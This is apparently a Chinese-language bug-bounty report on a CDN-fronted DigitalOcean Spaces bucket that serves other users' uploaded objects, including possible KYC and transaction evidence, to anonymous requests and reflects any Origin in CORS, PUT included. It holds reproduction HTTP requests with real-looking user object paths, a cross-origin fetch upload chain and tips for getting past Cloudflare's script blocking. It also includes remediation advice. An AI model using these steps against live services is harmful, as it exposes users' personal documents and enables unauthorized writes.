# 对象存储桶：匿名对象可读 + CORS 反射任意 Origin（含 PUT 预检）

## 1. 结论

前端 CDN 子域 `https://assets.<主域>/` 回源 DigitalOcean Spaces（Ceph RGW，桶 `nosh`，fra1）。该桶的访问控制有两个独立缺陷：

1. **对象级授权缺失**：桶禁止匿名列举（`403 AccessDenied`），但桶内对象实为 `public-read`。任何拿到对象 URL 的一方零凭据可读——包括他人上传的图片、交易凭证、KYC 类材料。
2. **CORS 配置为反射任意 Origin**：`OPTIONS` 预检回显攻击者 Origin，`Access-Control-Allow-Methods: PUT`，`Access-Control-Allow-Headers: content-type,x-amz-acl`。对象 `GET` 响应带 `Access-Control-Allow-Origin: *`。后果是任意网页可跨源读取桶对象，并可把泄露到的预签名 PUT URL 当作跨源上传通道（写 `x-amz-acl` 也被放行）。

访问控制退化为「URL 保密」：key 含随机段不可枚举，但匿名业务接口就在当「对象 URL 分发器」。CWE-284 / CWE-942。

> 根因侧（预签名 PUT 被服务端写死 `x-amz-acl=public-read`、KYC 前端无鉴权 fetch）见同产品另一条：`nosh-v2-uploads-presigned-put-public-read-acl-anon-object-re`。本条聚焦**浏览器侧可利用性**：跨源读取 + 跨源上传预检。

## 2. 前置条件

- 全程匿名：无需 Cookie / Authorization / API Key。
- 需要**至少一个已知对象 URL**；URL 来源：
  - `GET https://api.<主域>/v2/settings`（匿名，实测 30084B，含 76 个 `https://assets.<主域>/{userId}/{rand}.png`）
  - `GET https://api.<主域>/v2/card/categories`（匿名，实测 15983B，81 个旧域名对象，301 到同一桶）
  - 前端 bundle / 页面 `<img>` / 客服与邮件转发 / Referer 日志
- `api.<主域>` 前置 Cloudflare 对脚本瞬时 403（约 4.5KB 拦截页），新建连接重试、带浏览器 UA + 主域 `Origin`/`Referer` 即可回源。
- 执行机有系统代理时用 `curl --noproxy '*'` 或按需切换出口，避免落到不同边缘污染判据。

## 3. 复现

### 3.1 匿名 URL 分发器（拿对象 URL）

```http
GET /v2/settings HTTP/1.1
Host: api.<主域>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Origin: https://<主域>
Referer: https://<主域>/
（无 Authorization、无 Cookie）
```

```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 30084

… "pastWinners":[ … {"image":"https://assets.<主域>/65c0d2a7e550cd193b013421/1GWjs1qnJQLnD0j8QB-_5.png"} … ]
```

一次响应里可提取 76 个真实上传对象 URL，覆盖 2 个不同 userId（分布 57 / 19）。

### 3.2 匿名读他人对象 + 响应侧 CORS

```http
GET /67976de18ff78e35c9f11bd8/--HzTlecL0QbPTQgghXlq.png HTTP/1.1
Host: assets.<主域>
Origin: https://evil.test
（无 Cookie、无 Authorization）
```

```
HTTP/2 200
Content-Type: image/png
Content-Length: 220292
Access-Control-Allow-Origin: *
ETag: "..."
X-Amz-Request-Id: tx00000cd40d2c4809add53-...-fra1b
```

第二个对象对照：`/60ade92621a27800155a3888/2U6eHLwuuhuS-V1wrzfX8.png` → `200 image/png 75716`。

### 3.3 预检放行 PUT（跨源写前提）

```http
OPTIONS /a/b.png HTTP/1.1
Host: assets.<主域>
Origin: https://evil.test
Access-Control-Request-Method: PUT
Access-Control-Request-Headers: content-type,x-amz-acl
```

```
HTTP/2 200
Access-Control-Allow-Origin: https://evil.test
Access-Control-Allow-Methods: PUT
Access-Control-Allow-Headers: content-type,x-amz-acl
```

浏览器侧利用链：
1. 任意站点 JS `fetch(泄露来的预签名 PUT URL, {method:'PUT', headers:{'x-amz-acl':'public-read'}})` —— 预检通过、桶放行；
2. 对象落盘后，同源 `fetch` 该对象 URL 读取响应体（`ACAO: *`）—— 表单/凭证内容被跨源取走。

注意：预签名 URL 本身有过期时间（分钟级）且含签名，必须来自实际泄露（前端 bundle、日志、分享链接、客服转发），纯 CORS 不能凭空获得写权限。

### 3.4 边界对照（限定影响面）

```http
GET /?list-type=2 HTTP/1.1
Host: assets.<主域>
```

```
HTTP/2 403
Content-Type: application/xml

<Error><Code>AccessDenied</Code><Message></Message><BucketName>nosh</BucketName><RequestId>tx00000250e11ef693f2563-...</RequestId></Error>
```

`?prefix=`、`?delimiter=/`、`?uploads`、`?max-keys=10` 同结果。直连源站 `https://nosh.fra1.digitaloceanspaces.com/?list-type=2&max-keys=10` 同样 403（排除 CDN 归一化）。

staging 是**独立桶** `nosh.staging`：

```http
GET / HTTP/1.1
Host: staging.assets.<主域>
→ HTTP/2 403  <Error><Code>AccessDenied</Code><BucketName>nosh.staging</BucketName>...</Error>
```

根与列举均 403、未发现可读对象 —— staging 公共读假设不成立，不要合并结论。

### 3.5 对象归属佐证

```http
GET /v2/kyc/user/67976de18ff78e35c9f11bd8 HTTP/1.1
Host: api.<主域>
（无 Authorization）
```

```
HTTP/2 401
{"success":false,"message":"unauthenticated, please try logging in again"}
```

存在性对照：不存在/非法 id 返回 `400 no such user` / `400 invalid id`。401 而非 400 说明 URL 里的 userId 是真实注册用户（详细 oracle 见同产品 `usenosh-api-v2-upload-userid-preauth-existence-oracle`）。

## 4. 判据

| # | 观察 | 判定 |
|---|---|---|
| 1 | 匿名 GET 对象 → 200 + 正确 `Content-Type`/`Content-Length` | 对象级授权缺失成立（public-read） |
| 2 | 响应 `Access-Control-Allow-Origin: *` | 任意源可跨读该对象 |
| 3 | `OPTIONS` → `ACAO` 回显攻击者 Origin + `Allow-Methods: PUT` + `Allow-Headers` 含 `x-amz-acl` | 任意网页可跨源 PUT（配合泄露预签名 URL） |
| 4 | `?list-type=2` 403 `AccessDenied`（CDN 与源站一致） | 禁止列举，影响面写「需已知/泄露 URL」 |
| 5 | 匿名业务接口 body 里出现桶对象 URL 且可 200 下载 | 分发器成立，"URL 保密"失效 |

## 5. 影响

- 交易纠纷凭证 / KYC 证件 / 用户头像 → 公共 CDN 对象，无过期；URL 一旦出现在任何渠道即永久可读。
- 匿名 `/v2/settings`、`/v2/card/categories` 持续产出新对象 URL，形成自动化收割面。
- CORS 反射使攻击者页面可直接把对象内容读进 JS（无需诱导受害者下载），并可将泄露的预签名 URL 用于跨源写入。

## 6. 修复方向

- 对象默认 `private`；签发去掉 `x-amz-acl`；下载走带短期签名/鉴权的后端代理。
- 桶 CORS 白名单写死业务 Origin，删除 `PUT` 与 `x-amz-acl` 的 Allow 项，禁止 `*`。
- KYC/凭证放独立私有前缀 + bucket policy 仅允许可信 principal + 审计日志。

## 7. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 403 + 4~5KB Cloudflare 页 | CF 边缘拦脚本，不是对象不可读 | 新建连接重试 3–10 次、换出口 IP、加浏览器 UA/Origin |
| 403 `SignatureDoesNotMatch` | 预签名 URL 过期或 PUT 多加了未签名头 | 重新签发，只带 `Content-Type`/`x-amz-acl` |
| PUT 200 但匿名 GET 403 | ACL 被改写或桶策略覆盖 object ACL | 该点已修复，标 negative |
| 200 但 body 是 HTML | 打到了前端站点 | CDN/桶在 assets 子域，API 在 api 子域 |
| GET 200 但无 ACAO 头 | 桶未开 CORS 或只开 GET 白名单 Origin | 跨源读不成立，仅能直连下载 |
| `ACAO: *` 同时 `Allow-Credentials: true` | 浏览器会拒绝该组合 | 不要据此宣称「带凭据跨源」；本例只成立无凭据 CORS |
| 对象 key 猜不到 | 桶禁止列举、随机段不可枚举 | 从匿名接口/前端 bundle/日志/客服材料取 URL，别写「可枚举」 |